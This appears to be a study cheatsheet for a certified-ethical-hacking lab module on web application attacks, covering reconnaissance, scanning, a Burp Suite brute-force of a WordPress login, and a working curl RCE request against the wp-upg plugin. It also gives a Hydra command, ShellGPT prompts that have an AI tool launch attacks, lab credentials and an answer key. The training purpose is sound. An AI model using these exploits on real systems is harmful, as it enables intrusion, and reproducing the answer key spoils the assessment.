# HACKING WEB APPLICATIONS - ULTIMATE MIND MAP CHEATSHEET

---

## 🌳 THE BIG PICTURE

```
HACKING WEB APPLICATIONS
│
├── WHAT? → Finding and exploiting vulnerabilities in web apps
├── WHY?  → Test security of websites before attackers do
├── HOW?  → Footprint → Scan → Attack → Exploit → Report
│
├── WHAT IS A WEB APPLICATION?
│   ├── Software that runs in a web browser
│   ├── Uses server-side scripts (ASP, PHP, JSP)
│   ├── Uses client-side scripts (HTML, JavaScript)
│   ├── Communicates with databases
│   ├── Examples: online banking, email, social media, shopping
│   └── Accessed via URL in browser
│
├── WHY ATTACKERS TARGET WEB APPS:
│   ├── Runs on port 80/443 (goes through firewalls)
│   ├── Directly accesses corporate data
│   ├── Often insufficiently tested
│   ├── Many undiscovered vulnerabilities
│   └── Everyone uses web apps daily
│
├── COMMON ATTACK TYPES:
│   ├── SQL Injection
│   ├── Cross-Site Scripting (XSS)
│   ├── Cross-Site Request Forgery (CSRF)
│   ├── Brute-force attacks
│   ├── Remote Code Execution (RCE)
│   ├── Parameter tampering
│   ├── Broken authentication
│   ├── Insecure deserialization
│   └── Security misconfiguration
│
└── DIFFERENCE FROM WEB SERVER HACKING:
    ├── Web Server = the platform/software hosting sites
    └── Web Application = the actual app/website running on it
```

---

## 🖥️ LAB ENVIRONMENT MAP

```
NETWORK: 10.10.1.0/24
│
├── 🟥 Parrot Security (10.10.1.13)
│   ├── Login: attacker / toor
│   ├── Role: ATTACKER in all labs
│   ├── Tools: Nmap, Telnet, OWASP ZAP, Burp Suite,
│   │          WPScan, curl, Wapiti, ShellGPT
│   └── Used in: All labs
│
├── 🟩 Windows 11 (10.10.1.11)
│   ├── Login: Admin / Pa$$w0rd
│   ├── Role: SmartScanner machine
│   ├── Tools: SmartScanner
│   └── Used in: Lab 1 Task 3
│
├── 🟦 Windows Server 2019 (10.10.1.19)
│   ├── Hosts: www.moviescope.com
│   ├── Role: Target web server
│   └── Used in: Lab 1 Task 1, Task 2
│
├── 🟪 Windows Server 2022 (10.10.1.22)
│   ├── Login: CEH\Administrator / Pa$$w0rd
│   ├── Hosts: WordPress site (http://10.10.1.22:8080/CEH)
│   ├── Tools: WampServer
│   └── Used in: Lab 2 Task 1, Task 2
│
└── EXTERNAL TARGETS:
    ├── www.moviescope.com (footprinting, spidering, scanning)
    ├── www.goodshopping.com (mentioned)
    └── www.certifiedhacker.com (vulnerability scanning, AI)
```

---

## 📘 LAB 1: FOOTPRINT THE WEB INFRASTRUCTURE

### WHAT IS WEB APP FOOTPRINTING
```
WEB APP FOOTPRINTING:
│
├── WHAT? → Gathering maximum info about target web application
├── WHY?  → Find attack surface, technologies, vulnerabilities
│
├── FOUR KEY TASKS:
│   ├── 1. Server Discovery → Find physical servers
│   ├── 2. Service Discovery → Find running services
│   ├── 3. Server Identification → Banner grabbing
│   └── 4. Hidden Content Discovery → Find unlisted pages
│
└── TOOLS USED:
    ├── Nmap → Port/service scanning
    ├── Telnet → Banner grabbing
    ├── OWASP ZAP → Web spidering
    ├── SmartScanner → Vulnerability scanning
    └── Whois/DNS tools → Domain information
```

---

### 🔴 TASK 1: RECONNAISSANCE USING NMAP AND TELNET

#### HOW - Step by Step
```
Machine: Parrot Security (10.10.1.13)
Target: www.moviescope.com (hosted on 10.10.1.19)
│
├── STEP 1: Become root
│   ├── sudo su (password: toor)
│   └── cd
│
├── SCAN 1: Port and Service Discovery
│   │
│   ├── COMMAND:
│   │   └── nmap -T4 -A -v www.moviescope.com
│   │       ├── -T4 = timing template (fast)
│   │       ├── -A  = aggressive scan (OS, version, scripts, traceroute)
│   │       └── -v  = verbose output
│   │
│   └── RESULT:
│       ├── Open ports and services
│       ├── Target machine name
│       ├── NetBIOS name
│       ├── DNS name
│       ├── MAC address
│       ├── Operating system
│       └── IP address: 10.10.1.19
│
├── SCAN 2: Banner Grabbing with Telnet
│   │
│   ├── COMMAND:
│   │   └── telnet www.moviescope.com 80
│   │
│   ├── After connecting, type:
│   │   └── GET / HTTP/1.0
│   │   └── Press Enter TWICE
│   │
│   └── RESULT:
│       ├── Server: Microsoft-IIS/10.0
│       ├── Technology: ASP.NET
│       └── Content-Type, Last-Modified, etc.
│
└── INFORMATION GATHERED:
    ├── Server software: Microsoft-IIS/10.0
    ├── Technology: ASP.NET
    ├── IP: 10.10.1.19
    └── Various open ports
```

---

### 🔴 TASK 2: WEB SPIDERING USING OWASP ZAP

#### WHAT IS WEB SPIDERING
```
WEB SPIDERING (CRAWLING):
│
├── WHAT? → Automatically discovering ALL pages on a website
├── WHY?  → Find hidden content, directories, files
├── HOW?  → Tool follows every link and maps the entire site
│
├── WHAT IT FINDS:
│   ├── Hidden pages not linked from main page
│   ├── Admin panels
│   ├── Backup files
│   ├── Configuration files
│   ├── Log files
│   ├── Test pages
│   └── Unlisted functionality
│
└── OWASP ZAP:
    ├── Free, open-source security testing tool
    ├── Automated scanner + manual tools
    ├── Performs spidering AND vulnerability scanning
    └── For all skill levels
```

#### HOW - Step by Step
```
Machine: Parrot Security (10.10.1.13)
Target: www.moviescope.com
│
├── STEP 1: Launch OWASP ZAP
│   ├── sudo su (password: toor)
│   ├── cd
│   ├── Type: zaproxy
│   └── Wait for initialization
│
├── STEP 2: Configure session
│   ├── Select "No, I do not want to persist this session"
│   └── Click Start
│
├── STEP 3: Start Automated Scan
│   ├── Click "Automated Scan" under Quick Start
│   ├── URL to attack: www.moviescope.com
│   └── Click "Attack"
│
├── STEP 4: Observe Spidering
│   ├── Spider tab → shows discovered URLs
│   ├── URLs tab → lists all found links
│   └── Messages tab → detailed URL information
│
├── STEP 5: Review Active Scan
│   ├── Active Scan tab → shows scanned links
│   └── Wait for completion
│
└── STEP 6: Check Results
    ├── Alerts tab → vulnerabilities found
    ├── Spider → URLs tab → hidden content
    └── Spider → Messages tab → detailed info
```

#### KEY OWASP ZAP TABS
```
OWASP ZAP INTERFACE:
│
├── Quick Start → Launch automated scans
├── Spider Tab:
│   ├── URLs → All discovered links
│   └── Messages → Detailed URL information ← ANSWER
├── Active Scan → Vulnerability scanning results
├── Alerts → Found vulnerabilities categorized by severity
└── Sites → Tree view of discovered site structure
```

---

### 🔴 TASK 3: VULNERABILITY SCANNING USING SmartScanner

#### WHAT IS SmartScanner
```
SmartScanner:
│
├── WHAT? → AI-powered web application vulnerability scanner
├── HOW? → Uses machine learning to reduce false positives
├── PURPOSE → Find security weaknesses automatically
│
├── AI FEATURES:
│   ├── Identifies vulnerable pages
│   ├── Detects custom 404 pages
│   ├── Identifies input vectors
│   ├── Fingerprints the target
│   └── Calculates security risk
│
└── OUTPUT:
    ├── Found issues list
    ├── Severity ratings
    ├── Descriptions
    ├── Recommendations
    └── CWE references
```

#### HOW - Step by Step
```
Machine: Windows 11 (10.10.1.11)
Target: www.moviescope.com
│
├── STEP 1: Launch SmartScanner
│   ├── Search "smartscanner" in search bar
│   └── Open it
│
├── STEP 2: Start Scan
│   ├── Enter: www.moviescope.com
│   └── Click Scan button
│
├── STEP 3: Wait for scan to complete
│
├── STEP 4: Analyze Results
│   │
│   ├── VULNERABILITY 1: Password Sent Over HTTP
│   │   ├── Click to expand
│   │   ├── Description: Passwords transmitted over unencrypted HTTP
│   │   ├── Risk: Attackers can sniff passwords
│   │   └── Reference: CWE-319
│   │
│   ├── VULNERABILITY 2: X-Frame-Options Header Missing
│   │   ├── Severity: LOW
│   │   ├── Risk: Site vulnerable to clickjacking
│   │   └── Fix: Add X-Frame-Options header
│   │
│   └── VULNERABILITY 3: X-Content-Type-Options Header Missing
│       ├── Risk: Browsers can perform MIME sniffing
│       └── Fix: Add X-Content-Type-Options header
│
└── STEP 5: Check recommendations for each vulnerability
```

---

## 📘 LAB 2: PERFORM WEB APPLICATION ATTACKS

### 🔴 TASK 1: BRUTE-FORCE ATTACK USING BURP SUITE

#### WHAT IS BURP SUITE
```
BURP SUITE:
│
├── WHAT? → Integrated web application security testing platform
├── PURPOSE → Intercept, analyze, and attack web applications
│
├── KEY COMPONENTS:
│   ├── Proxy → Intercepts browser traffic
│   ├── Spider → Crawls web applications
│   ├── Scanner → Finds vulnerabilities
│   ├── Intruder → Automated attacks (brute-force)
│   ├── Repeater → Resend individual requests
│   └── Sequencer → Analyze token randomness
│
└── HOW IT WORKS:
    ├── Sits between browser and web server
    ├── Captures ALL HTTP requests/responses
    ├── Allows modification before forwarding
    └── Automates attacks with wordlists
```

#### WHAT IS A BRUTE-FORCE ATTACK
```
BRUTE-FORCE ATTACK:
│
├── WHAT? → Try every possible username/password combination
├── TOOL? → Burp Suite Intruder with Cluster Bomb attack
│
├── CLUSTER BOMB EXPLAINED:
│   ├── Has TWO payload positions (username + password)
│   ├── Tries ALL combinations of both lists
│   ├── Example with 3 usernames and 3 passwords:
│   │   ├── user1 + pass1
│   │   ├── user1 + pass2
│   │   ├── user1 + pass3
│   │   ├── user2 + pass1
│   │   ├── user2 + pass2
│   │   ├── user2 + pass3
│   │   ├── user3 + pass1
│   │   ├── user3 + pass2
│   │   └── user3 + pass3
│   └── = 9 total attempts (3 × 3)
│
└── HOW TO IDENTIFY SUCCESS:
    ├── Different STATUS code (302 vs 200)
    └── Different LENGTH of response
```

#### HOW - Step by Step
```
Target: WordPress site at http://10.10.1.22:8080/CEH
│
├── PRE-STEP: Ensure WampServer running on Windows Server 2022
│   ├── Switch to Windows Server 2022
│   ├── Search "wampserver64" and launch
│   ├── Click Show hidden icons
│   └── Wait for icon to turn GREEN
│
├── PHASE 1: SET UP BROWSER PROXY (Parrot Security)
│   │
│   ├── STEP 1: Open Firefox → go to WordPress login page
│   │   └── http://10.10.1.22:8080/CEH/wp-login.php?
│   │
│   ├── STEP 2: Configure proxy in Firefox
│   │   ├── Menu icon → Settings
│   │   ├── Search "proxy" → click Settings
│   │   ├── Select "Manual proxy configuration"
│   │   ├── HTTP Proxy: 127.0.0.1
│   │   ├── Port: 8080
│   │   ├── Check "Also use this proxy for HTTPS"
│   │   └── Click OK
│   │
│   └── Minimize browser
│
├── PHASE 2: LAUNCH BURP SUITE
│   │
│   ├── STEP 3: Open Burp Suite
│   │   ├── Applications → Pentesting → Web Application Analysis
│   │   │   → Web Application Proxies → Burpsuite CE
│   │   ├── Click OK → I Accept
│   │   ├── Select "Temporary project" → Next
│   │   ├── Select "Use Burp defaults" → Start Burp
│   │   └── Click Proxy tab
│   │
│   └── STEP 4: Verify interception is ON
│       └── Button should say "Intercept is on"
│
├── PHASE 3: CAPTURE LOGIN REQUEST
│   │
│   ├── STEP 5: Submit test credentials
│   │   ├── Switch to Firefox
│   │   ├── On WordPress login page
│   │   ├── Username: admin
│   │   ├── Password: password
│   │   └── Click Log In
│   │
│   └── STEP 6: Send to Intruder
│       ├── Switch to Burp Suite
│       ├── See captured HTTP request
│       ├── Right-click → "Send to Intruder"
│       └── Observe captured credentials in request
│
├── PHASE 4: CONFIGURE INTRUDER ATTACK
│   │
│   ├── STEP 7: Click Intruder tab → Positions tab
│   │
│   ├── STEP 8: Clear default positions
│   │   └── Click "Clear §" button
│   │
│   ├── STEP 9: Select attack type
│   │   └── Choose "Cluster bomb" from dropdown
│   │
│   ├── STEP 10: Mark payload positions
│   │   ├── Select "admin" text → click "Add §"
│   │   ├── Select "password" text → click "Add §"
│   │   └── Both values now wrapped in § symbols
│   │
│   ├── STEP 11: Load username wordlist (Payload set 1)
│   │   ├── Click Payloads tab
│   │   ├── Payload set: 1
│   │   ├── Payload type: Simple list
│   │   ├── Click Load...
│   │   └── Select: /home/attacker/Desktop/CEHv13 Module 14
│   │       Hacking Web Applications/Wordlist/username.txt
│   │
│   └── STEP 12: Load password wordlist (Payload set 2)
│       ├── Payload set: 2
│       ├── Payload type: Simple list
│       ├── Click Load...
│       └── Select: .../Wordlist/password.txt
│
├── PHASE 5: LAUNCH ATTACK
│   │
│   ├── STEP 13: Click "Start attack"
│   ├── Click OK on notification
│   ├── Wait for progress bar to complete
│   │
│   └── STEP 14: Identify successful login
│       ├── Look for DIFFERENT Status code (302)
│       ├── Look for DIFFERENT Length (1155)
│       ├── Click on that row
│       └── Read credentials in Raw tab:
│           ├── Username: admin
│           └── Password: qwerty@123
│
└── PHASE 6: VERIFY LOGIN
    ├── Turn off interception (Intercept is off)
    ├── Remove browser proxy (No proxy)
    ├── Go to WordPress login page
    ├── Enter: admin / qwerty@123
    ├── Click Log In
    └── SUCCESS! Welcome to WordPress!
```

#### BURP SUITE ATTACK FLOW
```
BROWSER                  BURP SUITE              WORDPRESS SERVER
(Firefox)                (127.0.0.1:8080)        (10.10.1.22:8080)
│                            │                        │
├── Login attempt ─────→    │                        │
│   admin/password           ├── INTERCEPTS           │
│                            ├── Send to Intruder     │
│                            │                        │
│                            ├── INTRUDER:             │
│                            │   Cluster Bomb attack   │
│                            │                        │
│                            ├── admin/pass1 ────────→│ ← FAIL (200)
│                            ├── admin/pass2 ────────→│ ← FAIL (200)
│                            ├── admin/qwerty@123 ──→│ ← SUCCESS (302)
│                            ├── user2/pass1 ────────→│ ← FAIL (200)
│                            │   ... hundreds more    │
│                            │                        │
│                            └── FOUND: admin/qwerty@123
│                                Status=302, Length=1155
│
├── Login: admin/qwerty@123 ─────────────────────────→│
│   ◄── Welcome to WordPress! ───────────────────────┤
│                                                      │
└── ACCESS GRANTED!                                    │
```

---

### 🔴 TASK 2: REMOTE CODE EXECUTION (RCE) ATTACK

#### WHAT IS RCE
```
REMOTE CODE EXECUTION (RCE):
│
├── WHAT? → Execute commands on server from remote location
├── SEVERITY → CRITICAL (attacker gets full control)
├── HOW? → Exploit vulnerability in web application plugin
│
├── IN THIS LAB:
│   ├── Target: WordPress site with wp-upg plugin
│   ├── Plugin: User Post Gallery (vulnerable)
│   ├── Vulnerability: Unauthenticated RCE
│   └── No login needed to exploit!
│
└── SIMPLE ANALOGY:
    ├── Like finding a hidden microphone in a room
    ├── You can speak into it
    ├── And the computer in the room executes your commands
    └── Without ever entering the room (remote)
```

#### HOW - Step by Step
```
PHASE 1: ACTIVATE VULNERABLE PLUGIN (Windows Server 2022)
│
├── STEP 1: Ensure WampServer is running (green icon)
│
├── STEP 2: Login to WordPress
│   ├── Go to: http://10.10.1.22:8080/CEH/wp-login.php
│   ├── Username: admin
│   ├── Password: qwerty@123
│   └── Click Log In
│
├── STEP 3: Activate vulnerable plugin
│   ├── Hover over Plugins → Installed Plugins
│   ├── Find: User Post Gallery
│   ├── Click: Activate
│   └── Plugin is now active (and vulnerable!)
│
└── Leave website open


PHASE 2: SCAN FOR VULNERABILITIES (Parrot Security)
│
├── STEP 1: Get WPScan API Token
│   ├── Open Firefox → https://wpscan.com
│   ├── Login to account
│   ├── Click "Get Started" → "Start for free"
│   ├── Go to Edit Profile
│   └── Copy API Token
│
├── STEP 2: Run WPScan
│   ├── sudo su (password: toor)
│   ├── cd
│   └── wpscan --url http://10.10.1.22:8080/CEH
│       --api-token [YOUR_API_TOKEN]
│
├── STEP 3: Analyze results
│   ├── Find: Plugin(s) Identified section
│   ├── Vulnerable plugin: wp-upg
│   └── Vulnerability: Unauthenticated RCE
│
└── Now we know WHAT to exploit


PHASE 3: EXPLOIT THE VULNERABILITY
│
├── STEP 4: Execute RCE command
│   └── curl -i 'http://10.10.1.22:8080/CEH/wp-admin/
│       admin-ajax.php?action=upg_datatable
│       &field=field:exec:whoami:NULL:NULL'
│   │
│   ├── curl -i = make HTTP request, show headers
│   ├── admin-ajax.php = WordPress AJAX handler
│   ├── action=upg_datatable = exploit the plugin
│   ├── field:exec: = execute command
│   ├── whoami = command to run on server
│   └── NULL:NULL = padding parameters
│
└── RESULT:
    ├── Output: nt authority\system
    └── We have SYSTEM level access!
        └── Highest privilege on Windows!
```

#### RCE ATTACK FLOW
```
ATTACKER (Parrot)              WORDPRESS (Win Server 2022)
│                                │
├── WPScan → finds wp-upg vuln  │
│                                │
├── curl request with            │
│   exec:whoami ────────────────→│
│                                ├── wp-upg plugin processes
│                                ├── Executes: whoami
│                                ├── Result: nt authority\system
│   ◄── Response ────────────────┤
│                                │
├── Got: nt authority\system     │
│   = FULL SYSTEM ACCESS!        │
│                                │
└── Can now run ANY command      │
    on the server                │
```

---

## 📘 LAB 3: DETECT WEB APP VULNERABILITIES

### 🔴 TASK 1: USING WAPITI SCANNER

#### WHAT IS WAPITI
```
WAPITI:
│
├── WHAT? → Web application vulnerability scanner
├── METHOD → Black-box testing (no source code needed)
├── HOW? → Crawls website and tests for vulnerabilities
│
├── WHAT IT DETECTS:
│   ├── SQL Injections
│   ├── Cross-Site Scripting (XSS)
│   ├── Command injection
│   ├── Path traversal
│   ├── File inclusion
│   └── Other web vulnerabilities
│
└── OUTPUT → HTML report with detailed findings
```

#### HOW - Step by Step
```
Machine: Parrot Security (10.10.1.13)
Target: www.certifiedhacker.com
│
├── STEP 1: Setup Wapiti
│   ├── sudo su (password: toor)
│   ├── cd wapiti
│   ├── python3 -m venv wapiti3
│   ├── . wapiti3/bin/activate
│   └── pip install .
│
├── STEP 2: Run scan
│   └── wapiti -u https://www.certifiedhacker.com
│       (takes ~10 minutes)
│
├── STEP 3: Find report
│   ├── cd /root/.wapiti/generated_report/
│   ├── ls
│   └── See: certifiedhacker.com_xxxxxxxx_xxxx.html
│
├── STEP 4: Copy and open report
│   ├── cp certifiedhacker.com_*.html /home/attacker/
│   ├── Open new terminal
│   └── firefox certifiedhacker.com_*.html
│
└── STEP 5: Analyze report
    ├── View discovered vulnerabilities
    ├── See severity ratings
    └── Read detailed descriptions
```

---

## 📘 LAB 4: WEB APP HACKING USING AI

### 🔴 TASK 1: USING ShellGPT

#### ALL ShellGPT COMMANDS
```bash
# Setup
bash sgpt.sh
# Enter activation key

# === WAF DETECTION ===
sgpt --shell "Check if the target url www.certifiedhacker.com has web application firewall"

sgpt --shell "Check if the target url https://www.certifiedhacker.com is protected with web application firewall using wafwoof"

# === LOAD BALANCER DETECTION ===
sgpt --shell "Use load balancing detector on target domain yahoo.com."

# === WEBSITE FOOTPRINTING ===
sgpt --chat HWA --shell "Launch whatweb on the target website www.moviescope.com to perform website footprinting. Run a verbose scan and print the output. Save the results in file whatweb_log.txt."

# === VULNERABILITY SCANNING ===
sgpt --shell "Perform the Vulnerability scan on the target url www.moviescope.com"

sgpt --shell "Perform the Vulnerability scan on the target url www.moviescope.com using nmap"

# === ADVANCED SCANNING ===
sgpt --shell "Use Sn1per tool and scan the target url www.moviescope.com for web vulnerabilities and save result in file scan3.txt"

# === DIRECTORY DISCOVERY ===
sgpt --shell "Scan the web content of target url www.moviescope.com using Dirb"

sgpt --shell "Scan the web content of target url www.moviescope.com using Gobuster"

# === BRUTE FORCE ===
sgpt --shell "Attempt FTP login on target IP 10.10.1.11 with hydra using usernames and passwords file from /home/attacker/Wordlists"

# === CUSTOM SCRIPTS ===
sgpt --chat wah --shell "create and run a custom script for web application footprinting and vulnerability scanning. The target url is www.certifiedhacker.com"

sgpt --chat wah --shell "create and run a custom python script with proper indentation for web application footprinting and vulnerability scanning. The target url is www.certifiedhacker.com"

# === FUZZ TESTING ===
sgpt --shell "Fuzz the target url www.moviescope.com using Wfuzz tool"
```

---

## 📋 ALL COMMANDS IN ONE PLACE

### Reconnaissance
```bash
# Port and service scan
nmap -T4 -A -v www.moviescope.com

# Banner grabbing
telnet www.moviescope.com 80
# Type: GET / HTTP/1.0
# Press Enter twice
```

### Web Spidering
```bash
# Launch OWASP ZAP
zaproxy
# Automated Scan → Enter URL → Attack
```

### Brute Force
```bash
# WPScan
wpscan --url http://10.10.1.22:8080/CEH --api-token [TOKEN]

# Hydra FTP
hydra -L Usernames.txt -P Passwords.txt ftp://10.10.1.11
```

### RCE Exploit
```bash
# Remote Code Execution via wp-upg plugin
curl -i 'http://10.10.1.22:8080/CEH/wp-admin/admin-ajax.php?action=upg_datatable&field=field:exec:whoami:NULL:NULL'
```

### Vulnerability Scanning
```bash
# Wapiti setup and scan
cd wapiti
python3 -m venv wapiti3
. wapiti3/bin/activate
pip install .
wapiti -u https://www.certifiedhacker.com

# View report
cd /root/.wapiti/generated_report/
firefox certifiedhacker.com_*.html
```

### Burp Suite Proxy Settings
```
Browser proxy: 127.0.0.1:8080
Attack type: Cluster bomb
Payload 1: username.txt
Payload 2: password.txt
Success indicator: Different Status (302) and Length
```

---

## ❓ ANSWERS TO ALL QUESTIONS

```
Q 14.1.1.1 → IP address of machine hosting www.moviescope.com?
ANSWER: 10.10.1.19

Q 14.1.1.2 → DNS server hosting www.moviescope.com?
ANSWER: moviescope.com

Q 14.1.1.3 → Server-side application used?
ANSWER: ASP.NET

Q 14.1.2.1 → Tab for detailed URL info during spidering?
ANSWER: Messages

Q 14.1.3.1 → CWE ID for "No redirects from HTTP to HTTPS"?
ANSWER: CWE-319

Q 14.2.1.1 → WordPress credentials obtained?
ANSWER: admin/qwerty@123

Q 14.2.2.1 → Plugin exploited for RCE?
ANSWER: wp-upg

Q 13.3.1.1 → Status code of /docs on certifiedhacker.com?
ANSWER: 302
```

---

## 🧩 HOW ALL LABS CONNECT

```
COMPLETE WEB APP HACKING PROCESS:
│
├── LAB 1: FOOTPRINTING (Gather Information)
│   ├── Task 1: Nmap + Telnet → Server type, ports, OS
│   ├── Task 2: OWASP ZAP → Hidden pages, all URLs
│   ├── Task 3: SmartScanner → Vulnerability list
│   └── LESSON: Know everything before attacking
│
├── LAB 2: ATTACKING (Exploit Vulnerabilities)
│   ├── Task 1: Burp Suite → Brute-force login credentials
│   ├── Task 2: WPScan + curl → RCE through vulnerable plugin
│   └── LESSON: Different attacks for different weaknesses
│
├── LAB 3: DETECTION (Find Vulnerabilities)
│   ├── Task 1: Wapiti → Black-box vulnerability scanning
│   └── LESSON: Automated tools find what manual testing misses
│
└── LAB 4: AI-ASSISTED (Automation)
    ├── Task 1: ShellGPT → Automate all tasks with AI
    └── LESSON: AI accelerates the entire process

FLOW:
Footprint → Spider → Scan → Find Vuln → Exploit → Report
```

---

## 🛡️ DEFENSE CHEATSHEET

```
HOW TO PROTECT WEB APPLICATIONS:
│
├── AGAINST BRUTE FORCE:
│   ├── Account lockout after failed attempts
│   ├── CAPTCHA on login forms
│   ├── Strong password policies
│   ├── Multi-factor authentication (MFA)
│   └── Rate limiting login attempts
│
├── AGAINST RCE:
│   ├── Keep all plugins updated
│   ├── Remove unused plugins
│   ├── Input validation and sanitization
│   ├── Least privilege principle
│   └── Regular security audits
│
├── AGAINST INFORMATION DISCLOSURE:
│   ├── Remove server version from headers
│   ├── Add security headers:
│   │   ├── X-Frame-Options
│   │   ├── X-Content-Type-Options
│   │   ├── Content-Security-Policy
│   │   └── Strict-Transport-Security
│   ├── Use HTTPS everywhere
│   └── Redirect HTTP to HTTPS
│
└── GENERAL:
    ├── Web Application Firewall (WAF)
    ├── Regular vulnerability scanning
    ├── Secure coding practices
    ├── Input validation
    ├── Output encoding
    └── Security testing before deployment
```

---

## 🔑 REMEMBER THESE FOREVER

```
1.  Web apps run on port 80/443 → bypass firewalls
2.  Footprint FIRST → Know your target
3.  Banner grabbing: telnet [target] 80 → GET / HTTP/1.0 + Enter×2
4.  OWASP ZAP → Spider + Active Scan in one tool
5.  Burp Suite → Intercept + Intruder for brute-force
6.  Cluster Bomb = tries ALL combinations of username AND password
7.  Status 302 + different Length = SUCCESSFUL login
8.  WPScan → WordPress-specific vulnerability scanner
9.  wp-upg plugin → Unauthenticated RCE vulnerability
10. curl with exec → Execute commands on remote server
11. Wapiti → Black-box web app vulnerability scanner
12. ShellGPT → AI automates everything with plain English
13. ALWAYS get authorization before testing!
```